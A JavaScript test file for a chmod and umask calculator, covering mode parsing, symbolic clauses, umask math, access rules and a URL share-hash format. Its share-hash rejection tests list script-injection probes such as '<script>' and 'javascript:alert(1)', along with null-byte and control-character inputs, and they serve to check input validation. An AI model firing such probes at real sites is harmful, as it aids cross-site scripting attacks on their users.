import test from 'node:test';
import assert from 'node:assert/strict';
import { createRequire } from 'node:module';
import { fileURLToPath } from 'node:url';
import { existsSync, readFileSync, readdirSync } from 'node:fs';
import { join } from 'node:path';
import vm from 'node:vm';

const require = createRequire(import.meta.url);
const engine = require('../src/chmod_engine.js');
const aclEngine = require('../src/acl_engine.js');
const remediationEngine = require('../src/remediation_engine.js');
const attackLab = require('../src/attack_lab_engine.js');
const projectRoot = fileURLToPath(new URL('..', import.meta.url));

let assertionCount = 0;
function counted(method) {
  return function countAssertion(...args) {
    assertionCount += 1;
    return assert[method](...args);
  };
}

const ok = counted('ok');
const equal = counted('equal');
const deepEqual = counted('deepEqual');
const throws = counted('throws');
const match = counted('match');
const notEqual = counted('notEqual');

function projectFile(relativePath) {
  return join(projectRoot, relativePath);
}

function readProjectFile(relativePath) {
  return readFileSync(projectFile(relativePath), 'utf8');
}

function symbolicApply(start, clause, objectType = 'file', umask = 0) {
  return engine.applySymbolicMode(start, clause, { objectType, umask });
}

function findingIds(mode, options = {}) {
  return engine.analyzeSecurity(mode, options).map((finding) => finding.id);
}

function hexToRgb(hex) {
  const found = /^#([0-9a-f]{6})$/i.exec(hex);
  if (!found) throw new TypeError(`expected a six digit hex color, got ${hex}`);
  const value = found[1];
  return [0, 2, 4].map((index) => parseInt(value.slice(index, index + 2), 16));
}

function relativeLuminance(rgb) {
  const [red, green, blue] = rgb.map((channel) => {
    const normalized = channel / 255;
    return normalized <= 0.03928 ? normalized / 12.92 : ((normalized + 0.055) / 1.055) ** 2.4;
  });
  return 0.2126 * red + 0.7152 * green + 0.0722 * blue;
}

function contrastRatioRgb(foreground, background) {
  const first = relativeLuminance(foreground);
  const second = relativeLuminance(background);
  return (Math.max(first, second) + 0.05) / (Math.min(first, second) + 0.05);
}

function contrastRatioHex(foreground, background) {
  return contrastRatioRgb(hexToRgb(foreground), hexToRgb(background));
}

function blendHexColors(foreground, background, alpha) {
  const fg = hexToRgb(foreground);
  const bg = hexToRgb(background);
  return fg.map((channel, index) => alpha * channel + (1 - alpha) * bg[index]);
}

function makeStubElement(tagName) {
  const element = {
    tagName: tagName || 'div',
    className: '',
    children: [],
    hidden: false,
    appendChild(child) {
      this.children.push(child);
      return child;
    }
  };
  let text = '';
  Object.defineProperty(element, 'textContent', {
    get() {
      return text;
    },
    set(value) {
      text = String(value);
      if (value === '') element.children = [];
    }
  });
  return element;
}

test('octal parser accepts canonical and compact forms and rejects invalid input', () => {
  const cases = [
    ['0', 0],
    ['7', 7],
    ['0000', 0],
    ['755', 0o755],
    ['0755', 0o755],
    ['0600', 0o600],
    ['4755', 0o4755],
    ['1777', 0o1777],
    ['7777', 0o7777]
  ];
  for (const [text, expected] of cases) {
    equal(engine.parseOctalMode(text), expected, text);
    equal(engine.formatOctal(expected), expected.toString(8).padStart(4, '0'));
  }
  equal(engine.parseOctalMode(0o4755), 0o4755);
  equal(engine.formatOctal(0), '0000');
  equal(engine.formatOctal(0o7777), '7777');

  const invalid = ['', ' ', '8888', '0o755', '07777', '-1', 'abc', '12.3'];
  for (const value of invalid) {
    throws(() => engine.parseOctalMode(value), undefined, value);
  }
  throws(() => engine.parseOctalMode(4096));
  throws(() => engine.parseOctalMode(-1));
  throws(() => engine.parseOctalMode(1.5));
  throws(() => engine.parseOctalMode(null));
});

test('binary conversion validates exact 12-bit strings', () => {
  equal(engine.modeToBinary(0), '000000000000');
  equal(engine.modeToBinary(0o7777), '111111111111');
  equal(engine.modeToBinary(0o755), '000111101101');
  equal(engine.binaryToMode('000111101101'), 0o755);
  equal(engine.binaryToMode('100000000000'), 0o4000);
  equal(engine.binaryToMode('010000000000'), 0o2000);
  equal(engine.binaryToMode('001000000000'), 0o1000);
  equal(engine.binaryToMode('000000000001'), 1);
  throws(() => engine.binaryToMode('101'));
  throws(() => engine.binaryToMode('1111111111111'));
  throws(() => engine.binaryToMode('00000000000x'));
  throws(() => engine.binaryToMode(null));
});

test('binary hero readout uses deterministic semantic three-bit groups', () => {
  equal(engine.formatBinaryGroups('000000000000'), '000 000 000 000');
  equal(engine.formatBinaryGroups('000110100100'), '000 110 100 100');
  equal(engine.formatBinaryGroups('111111111111'), '111 111 111 111');
  equal(engine.formatBinaryGroups(engine.modeToBinary(0o4755)), '100 111 101 101');
  throws(() => engine.formatBinaryGroups('101'));
  throws(() => engine.formatBinaryGroups('00000000000x'));
  throws(() => engine.formatBinaryGroups(null));

  const html = readProjectFile('index.html');
  const app = readProjectFile('src/app.js');
  ok(html.includes('<output id="binaryReadout" class="readout-value">000 110 100 100</output>'));
  ok(app.includes('engine.formatBinaryGroups(simulation.binary)'));
  equal(app.includes("simulation.binary.split('').join(' ')"), false);
});

test('exhaustive octal, binary, and ls round-trips cover every 12-bit mode', () => {
  for (let mode = 0; mode <= 0o7777; mode += 1) {
    const octal = engine.formatOctal(mode);
    const binary = engine.modeToBinary(mode);
    const ls = engine.modeToLsString(mode, 'file');
    equal(engine.parseOctalMode(octal), mode, `octal round-trip failed for ${octal}`);
    equal(engine.binaryToMode(binary), mode, `binary round-trip failed for ${binary}`);
    equal(engine.parseLsString(ls).mode, mode, `ls round-trip failed for ${ls}`);
  }
});

test('ls strings encode lowercase and uppercase special-bit execute interactions', () => {
  const cases = [
    [0, 'file', '----------'],
    [0o755, 'file', '-rwxr-xr-x'],
    [0o644, 'file', '-rw-r--r--'],
    [0o600, 'file', '-rw-------'],
    [0o4755, 'file', '-rwsr-xr-x'],
    [0o4655, 'file', '-rwSr-xr-x'],
    [0o2755, 'file', '-rwxr-sr-x'],
    [0o2744, 'file', '-rwxr-Sr--'],
    [0o1777, 'directory', 'drwxrwxrwt'],
    [0o1000, 'directory', 'd--------T'],
    [0o777, 'directory', 'drwxrwxrwx'],
    [0o070, 'file', '----rwx---']
  ];
  for (const [mode, objectType, expected] of cases) {
    equal(engine.modeToLsString(mode, objectType), expected, `${mode.toString(8)} ${objectType}`);
    const parsed = engine.parseLsString(expected);
    equal(parsed.mode, mode, expected);
    equal(parsed.objectType, objectType, expected);
  }
  equal(engine.parseLsString('drwxrwxrwt').typeChar, 'd');
  equal(engine.parseLsString('-rwsr-xr-x').typeChar, '-');
});

test('ls parser rejects malformed strings', () => {
  const invalid = [
    '',
    'rwxr-xr-x',
    '-rwxr-xr-x ',
    '-rwxr-xr-q',
    '-rwxr-xr-s',
    '-rwxr-xs-x',
    '-rwxr-xT-x',
    'erwxr-xr-x'
  ];
  for (const value of invalid) {
    throws(() => engine.parseLsString(value), undefined, value);
  }
});

test('ls parser classifies every POSIX file type indicator accurately', () => {
  const cases = [
    ['-rw-r--r--', '-', 'file', 0o644],
    ['drwxr-xr-x', 'd', 'directory', 0o755],
    ['lrwxrwxrwx', 'l', 'symlink', 0o777],
    ['crw-rw-rw-', 'c', 'char', 0o666],
    ['brw-rw----', 'b', 'block', 0o660],
    ['prw-r--r--', 'p', 'fifo', 0o644],
    ['srwxrwxrwx', 's', 'socket', 0o777]
  ];
  for (const [text, typeChar, objectType, mode] of cases) {
    const parsed = engine.parseLsString(text);
    equal(parsed.typeChar, typeChar, text);
    equal(parsed.objectType, objectType, text);
    equal(parsed.mode, mode, text);
  }
});

test('bulk listing skips non-regular and non-directory entries with exact reasons', () => {
  const listing = [
    'lrwxrwxrwx 1 alice staff 6 Jan  1 10:00 latest -> public',
    'crw-rw-rw- 1 root wheel 3, 2 Jan  1 10:00 null',
    'brw-rw---- 1 root disk 8, 1 Jan  1 10:00 sda1',
    'prw-r--r-- 1 alice staff 0 Jan  1 10:00 pipe',
    'srwxrwxrwx 1 alice staff 0 Jan  1 10:00 sock',
    '-rw-rw-rw- 1 alice staff 10 Jan  1 10:00 notes.txt'
  ].join('\n');
  const parsed = engine.parseLsListing(listing);
  deepEqual(parsed.entries.map((entry) => entry.path), ['notes.txt']);
  equal(parsed.entries[0].objectType, 'file');
  deepEqual(parsed.skipped.map((item) => item.reason), [
    'symbolic link, its own mode is not used for access',
    'character device, not audited',
    'block device, not audited',
    'named pipe, not audited',
    'socket, not audited'
  ]);
  const audit = engine.auditLsListing(listing);
  equal(audit.checkedCount, 1);
  equal(audit.riskyCount, 1);
  equal(audit.risks[0].command, 'chmod 0664 notes.txt');
});

test('engine source ships no dead decodeListedName helper', () => {
  const source = readProjectFile('src/chmod_engine.js');
  equal(source.includes('decodeListedName'), false);
  // Quoted or escaped names stay skipped rather than decoded by guesswork.
  equal(engine.parseLsListing("-rw-r--r-- 1 alice staff 12 Jan  1 10:00 'a b.txt'").entries.length, 0);
  equal(engine.parseLsListing("-rw-r--r-- 1 alice staff 12 Jan  1 10:00 'a b.txt'").skipped.length, 1);
});

test('symbolic parser preserves clauses, operators, and empty-who metadata', () => {
  const parsed = engine.parseSymbolicMode('u=rwX,g+r,o-rwx');
  equal(parsed.length, 3);
  equal(parsed[0].who, 'u');
  equal(parsed[0].operations.length, 1);
  equal(parsed[0].operations[0].operator, '=');
  equal(parsed[0].operations[0].permissions, 'rwX');
  equal(parsed[1].who, 'g');
  equal(parsed[1].operations[0].operator, '+');
  equal(parsed[2].who, 'o');
  equal(parsed[2].operations[0].operator, '-');
  deepEqual(Array.from(parsed[0].classes), ['user']);
  deepEqual(Array.from(parsed[1].classes), ['group']);
  deepEqual(Array.from(parsed[2].classes), ['other']);

  const implied = engine.parseSymbolicMode('+x')[0];
  equal(implied.who, '');
  equal(implied.impliedWho, true);
  deepEqual(Array.from(implied.classes), ['user', 'group', 'other']);

  const multi = engine.parseSymbolicMode('u+r-wx,go=rw');
  equal(multi[0].operations.length, 2);
  equal(multi[0].operations[0].permissions, 'r');
  equal(multi[0].operations[1].permissions, 'wx');
  equal(multi[1].operations[0].operator, '=');
});

test('symbolic parser rejects malformed clauses and permission-copy letters', () => {
  const invalid = [
    '',
    ' ',
    ',',
    'u+r,',
    ',u+r',
    'u+r,,g+r',
    'q+r',
    'u+q',
    'u =r',
    'u=r*',
    'u=g',
    'a=uo',
    'u+rw,'
  ];
  for (const value of invalid) {
    throws(() => engine.parseSymbolicMode(value), undefined, value);
  }
});

test('symbolic clauses reject stray characters instead of reading them as an assignment', () => {
  // These characters sit between + and = in ASCII, so an operator class written as a range matched them.
  const stray = ['.', '/', '0', '5', '9', ':', ';', '<'];
  const invalid = ['u=rwx;', 'u+x.', 'u=x5'];
  for (const character of stray) {
    invalid.push('u+x' + character, 'u=rw' + character, 'u' + character + 'x', character + 'x', 'u+r,g' + character + 'w');
  }
  for (const value of invalid) {
    throws(() => engine.parseSymbolicMode(value), /invalid symbolic clause/, value);
    throws(() => symbolicApply(0o644, value), /invalid symbolic clause/, value);
  }
  throws(() => engine.restoreWorkspace(engine.exportWorkspace({ symbolic: 'u+x.' })), /invalid symbolic clause/);

  const accepted = [
    ['u+x', 0o744],
    ['u-x', 0o644],
    ['u=x', 0o144],
    ['+x', 0o755],
    ['-w', 0o444],
    ['=rw', 0o666],
    ['u+r-wx', 0o444],
    ['u=rwX,g+r,o-rwx', 0o640]
  ];
  for (const [clause, expected] of accepted) {
    equal(symbolicApply(0o644, clause), expected, clause);
  }
});

test('symbolic application covers plus, minus, assignment, and comma chains', () => {
  const cases = [
    [0, 'u+r', 'file', 0, 0o400],
    [0, 'u+rw', 'file', 0, 0o600],
    [0, 'u+r,u+w,u+x', 'file', 0, 0o700],
    [0o777, 'go-w', 'file', 0, 0o755],
    [0o777, 'u=rw,g+r,o-rwx', 'file', 0, 0o670],
    [0, 'u=rwX,g+r,o-rwx', 'file', 0, 0o640],
    [0, 'u=rwX,g+r,o-rwx', 'directory', 0, 0o740],
    [0o700, 'u+r-wx', 'file', 0, 0o400],
    [0o777, 'u+', 'file', 0, 0o777],
    [0o777, 'a=', 'directory', 0, 0],
    [0o4755, 'u=rw', 'file', 0, 0o655],
    [0o1777, 'o=', 'directory', 0, 0o770]
  ];
  for (const [start, clause, objectType, umask, expected] of cases) {
    equal(symbolicApply(start, clause, objectType, umask), expected, `${clause} on ${start.toString(8)}`);
  }
});

test('conditional uppercase X uses the original unmodified mode and directory state', () => {
  const cases = [
    [0o644, 'a+X', 'file', 0o644],
    [0o600, 'u+X', 'file', 0o600],
    [0o100, 'g+X', 'file', 0o110],
    [0o001, 'u+X', 'file', 0o101],
    [0o600, 'a+X', 'directory', 0o711],
    [0o777, 'a+X', 'file', 0o777],
    [0, 'u+x,g+X', 'file', 0o100],
    [0o711, 'a=X', 'file', 0o111],
    [0o644, 'a=X', 'file', 0],
    [0o777, 'a-X', 'directory', 0o666],
    [0o644, 'a-X', 'file', 0o644]
  ];
  for (const [start, clause, objectType, expected] of cases) {
    equal(symbolicApply(start, clause, objectType), expected, `${clause} on ${start.toString(8)} ${objectType}`);
  }
});

test('symbolic special-bit rules cover SUID, SGID, and sticky behavior', () => {
  const cases = [
    [0, 'u+s', 0o4000],
    [0o644, 'u+s', 0o4644],
    [0o644, 'g+s', 0o2644],
    [0o644, 'a+s', 0o6644],
    [0o644, '+s', 0o6644],
    [0o644, 'o+s', 0o644],
    [0o6644, 'a-s', 0o644],
    [0o4644, 'u-s', 0o644],
    [0o2644, 'g-s', 0o644],
    [0o644, '+t', 0o1644],
    [0o644, 'o+t', 0o1644],
    [0o644, 'a+t', 0o1644],
    [0o644, 'u+t', 0o644],
    [0o644, 'g+t', 0o644],
    [0o1644, '-t', 0o644],
    [0o1644, 'a-t', 0o644]
  ];
  for (const [start, clause, expected] of cases) {
    equal(symbolicApply(start, clause, 'file'), expected, `${clause} on ${start.toString(8)}`);
  }
});

test('empty-who symbolic operations respect the umask filter', () => {
  equal(symbolicApply(0, '+w', 'file', 0o022), 0o200);
  equal(symbolicApply(0o777, '=rw', 'file', 0o022), 0o644);
  equal(symbolicApply(0o222, '-w', 'file', 0o022), 0o022);
  equal(symbolicApply(0, '+x', 'file', 0o111), 0);
  equal(symbolicApply(0, '+x', 'file', 0), 0o111);
  equal(symbolicApply(0, 'u+w', 'file', 0o222), 0o200);
});

test('absolute symbolic reconstruction is copy-ready and round-trips special bits', () => {
  const modes = [0, 0o644, 0o755, 0o1777, 0o4755, 0o2750, 0o7777, 0o0070];
  for (const mode of modes) {
    const symbolic = engine.symbolicAbsoluteMode(mode);
    match(symbolic, /^a=/);
    equal(symbolicApply(0, symbolic, 'directory'), mode, symbolic);
    equal(symbolicApply(0o7777, symbolic, 'directory'), mode, symbolic);
  }
  const commands = engine.chmodCommands(0o4755, 'helper binary');
  match(commands.octal, /^chmod 4755 /);
  ok(commands.octal.includes("'helper binary'"));
  match(commands.symbolic, /u\+s/);
});

test('umask creation math is exact bitwise AND-NOT rather than subtraction', () => {
  const umask011 = engine.umaskCreation(0o011);
  equal(umask011.fileMode, 0o666);
  equal(umask011.fileModeOctal, '0666');
  equal(umask011.directoryMode, 0o766);
  equal(umask011.directoryModeOctal, '0766');
  notEqual(umask011.fileModeOctal, '0655');
  match(umask011.subtractionWarning, /bitwise gate/);

  const cases = [
    [0, '0666', '0777'],
    [0o022, '0644', '0755'],
    [0o027, '0640', '0750'],
    [0o077, '0600', '0700'],
    [0o002, '0664', '0775'],
    [0o777, '0000', '0000']
  ];
  for (const [umask, fileExpected, dirExpected] of cases) {
    const result = engine.umaskCreation(umask);
    equal(result.fileModeOctal, fileExpected, `file umask ${umask.toString(8)}`);
    equal(result.directoryModeOctal, dirExpected, `dir umask ${umask.toString(8)}`);
    equal(result.fileMode, 0o666 & ~umask);
    equal(result.directoryMode, 0o777 & ~umask);
    equal(result.inverseUmask, (~umask) & 0o777);
  }

  equal(engine.parseUmask('0027'), 0o027);
  equal(engine.parseUmask('027'), 0o027);
  equal(engine.formatUmask(0o027), '0027');
  throws(() => engine.parseUmask('1777'));
  throws(() => engine.parseUmask('888'));
});

test('umask creation reports every octal string with four digits', () => {
  for (let umask = 0; umask <= 0o777; umask += 1) {
    const creation = engine.umaskCreation(umask);
    const label = `umask ${engine.formatUmask(umask)}`;
    for (const [key, value] of Object.entries(creation)) {
      if (key.endsWith('Octal')) match(value, /^[0-7]{4}$/, `${key} for ${label}`);
    }
    equal(creation.umaskOctal, engine.formatUmask(umask), label);
    equal(creation.inverseUmaskOctal, engine.formatOctal(creation.inverseUmask), label);
    equal(creation.fileModeOctal, engine.formatOctal(creation.fileMode), label);
    equal(creation.directoryModeOctal, engine.formatOctal(creation.directoryMode), label);
  }
  equal(engine.umaskCreation(0o022).inverseUmaskOctal, '0755');

  const html = readProjectFile('index.html');
  const staticOutput = (id) => html.match(new RegExp(`<output id="${id}"[^>]*>([^<]+)</output>`))[1];
  const defaults = engine.umaskCreation(0o022);
  equal(staticOutput('newFileMode'), defaults.fileModeOctal);
  equal(staticOutput('newDirMode'), defaults.directoryModeOctal);
  equal(staticOutput('inverseUmask'), defaults.inverseUmaskOctal);
});

test('umask simulator presets produce exact file and directory creation modes', () => {
  equal(engine.UMASK_PRESETS.length, 4);
  const expected = [
    ['default-0022', 0o022, '0644', '0755', '-rw-r--r--', 'drwxr-xr-x'],
    ['team-private-0027', 0o027, '0640', '0750', '-rw-r-----', 'drwxr-x---'],
    ['strict-private-0077', 0o077, '0600', '0700', '-rw-------', 'drwx------'],
    ['collaborative-0002', 0o002, '0664', '0775', '-rw-rw-r--', 'drwxrwxr-x']
  ];
  for (const [id, umask, fileOctal, dirOctal, fileLs, dirLs] of expected) {
    const preset = engine.umaskPresetById(id);
    ok(preset, id);
    equal(preset.umask, umask, id);
    const creation = engine.umaskCreation(preset.umask);
    equal(creation.fileModeOctal, fileOctal, id + ' file');
    equal(creation.directoryModeOctal, dirOctal, id + ' dir');
    equal(engine.modeToLsString(creation.fileMode, 'file'), fileLs, id + ' file ls');
    equal(engine.modeToLsString(creation.directoryMode, 'directory'), dirLs, id + ' dir ls');
    equal(creation.fileMode, 0o666 & ~umask, id + ' file math');
    equal(creation.directoryMode, 0o777 & ~umask, id + ' dir math');
  }
  equal(engine.umaskPresetById('missing'), null);
});

test('umask simulator handles edge cases 0000, 0777, and rejects invalid input', () => {
  const zero = engine.umaskCreation(0o000);
  equal(zero.fileModeOctal, '0666');
  equal(zero.directoryModeOctal, '0777');
  equal(zero.fileMode, 0o666 & ~0);
  equal(zero.directoryMode, 0o777 & ~0);

  const full = engine.umaskCreation(0o777);
  equal(full.fileModeOctal, '0000');
  equal(full.directoryModeOctal, '0000');
  equal(full.fileMode, 0o666 & ~0o777);
  equal(full.directoryMode, 0o777 & ~0o777);

  const custom = engine.umaskCreation(0o002);
  equal(custom.fileModeOctal, '0664');
  equal(custom.directoryModeOctal, '0775');

  throws(() => engine.parseUmask('888'));
  throws(() => engine.parseUmask('1777'));
  throws(() => engine.parseUmask(''));
  throws(() => engine.parseUmask('0o22'));
  throws(() => engine.parseUmask('-1'));
  throws(() => engine.parseUmask('22a'));
  throws(() => engine.umaskCreation('999'));
});

test('umask security verdict matches the resulting permission exposure', () => {
  const strict = engine.umaskSecurityVerdict(0o077);
  equal(strict.level, 'strict');
  match(strict.text, /[Oo]wner-only/);

  const team = engine.umaskSecurityVerdict(0o027);
  equal(team.level, 'good');
  match(team.text, /[Tt]eam-private/);

  const collaborative = engine.umaskSecurityVerdict(0o002);
  equal(collaborative.level, 'high');
  match(collaborative.text, /[Gg]roup-writable and world-readable/);

  const defaultUmask = engine.umaskSecurityVerdict(0o022);
  equal(defaultUmask.level, 'warning');
  match(defaultUmask.text, /[Ww]orld-readable/);

  const worldWritable = engine.umaskSecurityVerdict(0o000);
  equal(worldWritable.level, 'critical');
  match(worldWritable.text, /[Ww]orld-writable/);

  const otherWritable = engine.umaskSecurityVerdict(0o020);
  equal(otherWritable.level, 'critical');
  match(otherWritable.text, /[Ww]orld-writable/);

  for (let umask = 0; umask <= 0o777; umask += 1) {
    const verdict = engine.umaskSecurityVerdict(umask);
    ok(['critical', 'high', 'warning', 'good', 'strict'].includes(verdict.level), `umask ${umask.toString(8)} level`);
    ok(verdict.text.length > 20, `umask ${umask.toString(8)} text length`);
  }
});

test('share hash encode and decode round-trip preserves mode and umask', () => {
  const cases = [
    [0o644, 0o022, '#mode=0644&umask=0022'],
    [0o755, 0o027, '#mode=0755&umask=0027'],
    [0o600, 0o077, '#mode=0600&umask=0077'],
    [0o4755, 0o002, '#mode=4755&umask=0002'],
    [0o1777, 0o000, '#mode=1777&umask=0000'],
    [0o000, 0o777, '#mode=0000&umask=0777'],
    [0o7777, 0o777, '#mode=7777&umask=0777']
  ];
  for (const [mode, umask, expectedHash] of cases) {
    const hash = engine.encodeShareHash(mode, umask);
    equal(hash, expectedHash, `encode ${mode.toString(8)} ${umask.toString(8)}`);
    const decoded = engine.decodeShareHash(hash);
    equal(decoded.mode, mode, `decode mode ${expectedHash}`);
    equal(decoded.umask, umask, `decode umask ${expectedHash}`);
  }

  const modeOnly = engine.decodeShareHash('#mode=0644');
  equal(modeOnly.mode, 0o644);
  equal(modeOnly.umask, null);

  equal(engine.decodeShareHash(''), null);
  equal(engine.decodeShareHash('#'), null);
  equal(engine.decodeShareHash(null), null);
  equal(engine.decodeShareHash(undefined), null);

  for (let mode = 0; mode <= 0o7777; mode += 1) {
    for (const umask of [0o000, 0o022, 0o027, 0o077, 0o777]) {
      const hash = engine.encodeShareHash(mode, umask);
      const decoded = engine.decodeShareHash(hash);
      equal(decoded.mode, mode, `round-trip mode ${mode.toString(8)}`);
      equal(decoded.umask, umask, `round-trip umask ${umask.toString(8)}`);
    }
  }
});

test('share hash decode rejects malformed and hostile input', () => {
  const invalid = [
    '#mode=8888',
    '#mode=0644&umask=8888',
    '#mode=0644&umask=1777',
    '#mode=0644&umask=022',
    '#mode=0644&umask=00222',
    '#mode=12345',
    '#mode=',
    '#mode',
    '#umask=0022',
    '#mode=0644&umask=',
    '#mode=0644&foo=bar',
    '#mode=0644&umask=0022&extra=1',
    '#MODE=0644',
    '#mode=0x644',
    '#mode=-644',
    '#mode= 644',
    '#mode=0644 ',
    ' #mode=0644',
    '#mode=0644\n',
    '#mode=0644<script>',
    '#mode=0644&umask=0022#',
    '#mode=0644&&umask=0022',
    '#mode=0644;umask=0022',
    'javascript:alert(1)',
    '#mode=0644&umask=0022\u0000'
  ];
  for (const value of invalid) {
    throws(() => engine.decodeShareHash(value), undefined, JSON.stringify(value));
  }
  throws(() => engine.decodeShareHash(42));
  throws(() => engine.decodeShareHash({}));
  throws(() => engine.decodeShareHash(['#mode=0644']));
});

test('share hash encode rejects invalid mode and umask input', () => {
  throws(() => engine.encodeShareHash('8888', 0o022));
  throws(() => engine.encodeShareHash(0o644, '1777'));
  throws(() => engine.encodeShareHash('', ''));
  throws(() => engine.encodeShareHash(null, null));
  throws(() => engine.encodeShareHash(0o10000, 0o022));
  throws(() => engine.encodeShareHash(0o644, 0o1000));
});

test('share hash extended fields round-trip objectType, targetName, and childOwnedByActor', () => {
  // objectType only
  const hashType = engine.encodeShareHash(0o755, 0o022, { objectType: 'directory' });
  equal(hashType, '#mode=0755&umask=0022&type=d');
  const decodedType = engine.decodeShareHash(hashType);
  equal(decodedType.mode, 0o755);
  equal(decodedType.umask, 0o022);
  equal(decodedType.objectType, 'directory');
  equal(decodedType.targetName, null);
  equal(decodedType.childOwnedByActor, null);

  // file type
  const hashFile = engine.encodeShareHash(0o644, 0o022, { objectType: 'file' });
  equal(hashFile, '#mode=0644&umask=0022&type=f');
  equal(engine.decodeShareHash(hashFile).objectType, 'file');

  // targetName only (URL-encoded)
  const hashTarget = engine.encodeShareHash(0o600, 0o077, { targetName: 'id_ed25519' });
  equal(hashTarget, '#mode=0600&umask=0077&target=id_ed25519');
  equal(engine.decodeShareHash(hashTarget).targetName, 'id_ed25519');

  // targetName with spaces and special chars (URL-encoded)
  const hashSpecial = engine.encodeShareHash(0o644, 0o022, { targetName: '/tmp/my file (copy).txt' });
  const decodedSpecial = engine.decodeShareHash(hashSpecial);
  equal(decodedSpecial.targetName, '/tmp/my file (copy).txt');

  // childOwnedByActor
  const hashChild = engine.encodeShareHash(0o1777, 0o022, { childOwnedByActor: true });
  equal(hashChild, '#mode=1777&umask=0022&child=1');
  equal(engine.decodeShareHash(hashChild).childOwnedByActor, true);

  const hashNoChild = engine.encodeShareHash(0o1777, 0o022, { childOwnedByActor: false });
  equal(hashNoChild, '#mode=1777&umask=0022&child=0');
  equal(engine.decodeShareHash(hashNoChild).childOwnedByActor, false);

  // all fields combined
  const hashAll = engine.encodeShareHash(0o700, 0o077, {
    objectType: 'directory',
    targetName: '/home/user/.ssh',
    childOwnedByActor: true
  });
  const decodedAll = engine.decodeShareHash(hashAll);
  equal(decodedAll.mode, 0o700);
  equal(decodedAll.umask, 0o077);
  equal(decodedAll.objectType, 'directory');
  equal(decodedAll.targetName, '/home/user/.ssh');
  equal(decodedAll.childOwnedByActor, true);

  // fields can appear in any order after mode
  const hashReordered = '#mode=0644&target=id_rsa&type=f&umask=0022&child=0';
  const decodedReordered = engine.decodeShareHash(hashReordered);
  equal(decodedReordered.mode, 0o644);
  equal(decodedReordered.umask, 0o022);
  equal(decodedReordered.objectType, 'file');
  equal(decodedReordered.targetName, 'id_rsa');
  equal(decodedReordered.childOwnedByActor, false);

  // backward compatibility: old two-field format still decodes with nulls for new fields
  const legacy = engine.decodeShareHash('#mode=0644&umask=0022');
  equal(legacy.mode, 0o644);
  equal(legacy.umask, 0o022);
  equal(legacy.objectType, null);
  equal(legacy.targetName, null);
  equal(legacy.childOwnedByActor, null);

  // mode-only legacy format
  const modeOnly = engine.decodeShareHash('#mode=0755');
  equal(modeOnly.mode, 0o755);
  equal(modeOnly.umask, null);
  equal(modeOnly.objectType, null);
  equal(modeOnly.targetName, null);
  equal(modeOnly.childOwnedByActor, null);
});

test('share hash extended fields reject malformed and hostile input', () => {
  const invalid = [
    // invalid type values
    '#mode=0644&type=x',
    '#mode=0644&type=F',
    '#mode=0644&type=D',
    '#mode=0644&type=file',
    '#mode=0644&type=',
    // invalid child values
    '#mode=0644&child=2',
    '#mode=0644&child=yes',
    '#mode=0644&child=true',
    '#mode=0644&child=',
    // duplicate keys
    '#mode=0644&mode=0755',
    '#mode=0644&umask=0022&umask=0077',
    '#mode=0644&type=f&type=d',
    // mode not first
    '#umask=0022&mode=0644',
    '#type=f&mode=0644',
    // invalid target encoding
    '#mode=0644&target=%ZZ',
    '#mode=0644&target=%',
    // target too long (240 char limit after decode)
    '#mode=0644&target=' + 'A'.repeat(241),
    // control characters in decoded target
    '#mode=0644&target=' + encodeURIComponent('bad\x00name'),
    '#mode=0644&target=' + encodeURIComponent('bad\nname'),
    // unknown keys still rejected
    '#mode=0644&foo=bar',
    '#mode=0644&type=f&unknown=1',
    // hash too long
    '#' + 'mode=0644&' + 'x='.repeat(2000)
  ];
  for (const value of invalid) {
    throws(() => engine.decodeShareHash(value), undefined, JSON.stringify(value));
  }
});

test('share hash encode rejects invalid extended field input', () => {
  // invalid objectType
  throws(() => engine.encodeShareHash(0o644, 0o022, { objectType: 'symlink' }));
  throws(() => engine.encodeShareHash(0o644, 0o022, { objectType: 42 }));
  // targetName with control characters
  throws(() => engine.encodeShareHash(0o644, 0o022, { targetName: 'bad\x00name' }));
  // targetName too long
  throws(() => engine.encodeShareHash(0o644, 0o022, { targetName: 'A'.repeat(241) }));
});

test('POSIX owner precedence denies owner even when group bits allow access', () => {
  const mode = 0o070;
  for (const action of ['read', 'write', 'execute_or_traverse']) {
    equal(engine.evaluateAccess(mode, 'owner', action, { objectType: 'file' }).allowed, false, `owner ${action}`);
    equal(engine.evaluateAccess(mode, 'group_member', action, { objectType: 'file' }).allowed, true, `group ${action}`);
    equal(engine.evaluateAccess(mode, 'other', action, { objectType: 'file' }).allowed, false, `other ${action}`);
  }
  match(engine.evaluateAccess(mode, 'owner', 'read', { objectType: 'file' }).reason, /only the user class/);
  equal(engine.evaluateAccess(mode, 'root', 'read', { objectType: 'file' }).allowed, true);
  equal(engine.evaluateAccess(mode, 'root', 'write', { objectType: 'file' }).allowed, true);
  equal(engine.evaluateAccess(mode, 'root', 'execute_or_traverse', { objectType: 'file' }).allowed, true);
});

test('file and directory access bits distinguish reading, writing, executing, and traversal', () => {
  equal(engine.evaluateAccess(0o400, 'owner', 'read', { objectType: 'file' }).allowed, true);
  equal(engine.evaluateAccess(0o400, 'owner', 'write', { objectType: 'file' }).allowed, false);
  equal(engine.evaluateAccess(0o400, 'owner', 'execute_or_traverse', { objectType: 'file' }).allowed, false);
  equal(engine.evaluateAccess(0o100, 'owner', 'execute_or_traverse', { objectType: 'file' }).allowed, true);
  equal(engine.evaluateAccess(0o040, 'group_member', 'read', { objectType: 'file' }).allowed, true);
  equal(engine.evaluateAccess(0o040, 'owner', 'read', { objectType: 'file' }).allowed, false);
  equal(engine.evaluateAccess(0o004, 'other', 'read', { objectType: 'file' }).allowed, true);
  equal(engine.evaluateAccess(0o004, 'group_member', 'read', { objectType: 'file' }).allowed, false);

  equal(engine.evaluateAccess(0o400, 'owner', 'read', { objectType: 'directory' }).allowed, true);
  equal(engine.evaluateAccess(0o400, 'owner', 'execute_or_traverse', { objectType: 'directory' }).allowed, false);
  equal(engine.evaluateAccess(0o100, 'owner', 'read', { objectType: 'directory' }).allowed, false);
  equal(engine.evaluateAccess(0o100, 'owner', 'execute_or_traverse', { objectType: 'directory' }).allowed, true);
});

test('root access has the regular-file execute exception', () => {
  for (const action of ['read', 'write']) {
    equal(engine.evaluateAccess(0, 'root', action, { objectType: 'file' }).allowed, true);
  }
  equal(engine.evaluateAccess(0, 'root', 'execute_or_traverse', { objectType: 'file' }).allowed, false);
  equal(engine.evaluateAccess(0o001, 'root', 'execute_or_traverse', { objectType: 'file' }).allowed, true);
  equal(engine.evaluateAccess(0, 'root', 'execute_or_traverse', { objectType: 'directory' }).allowed, true);
});

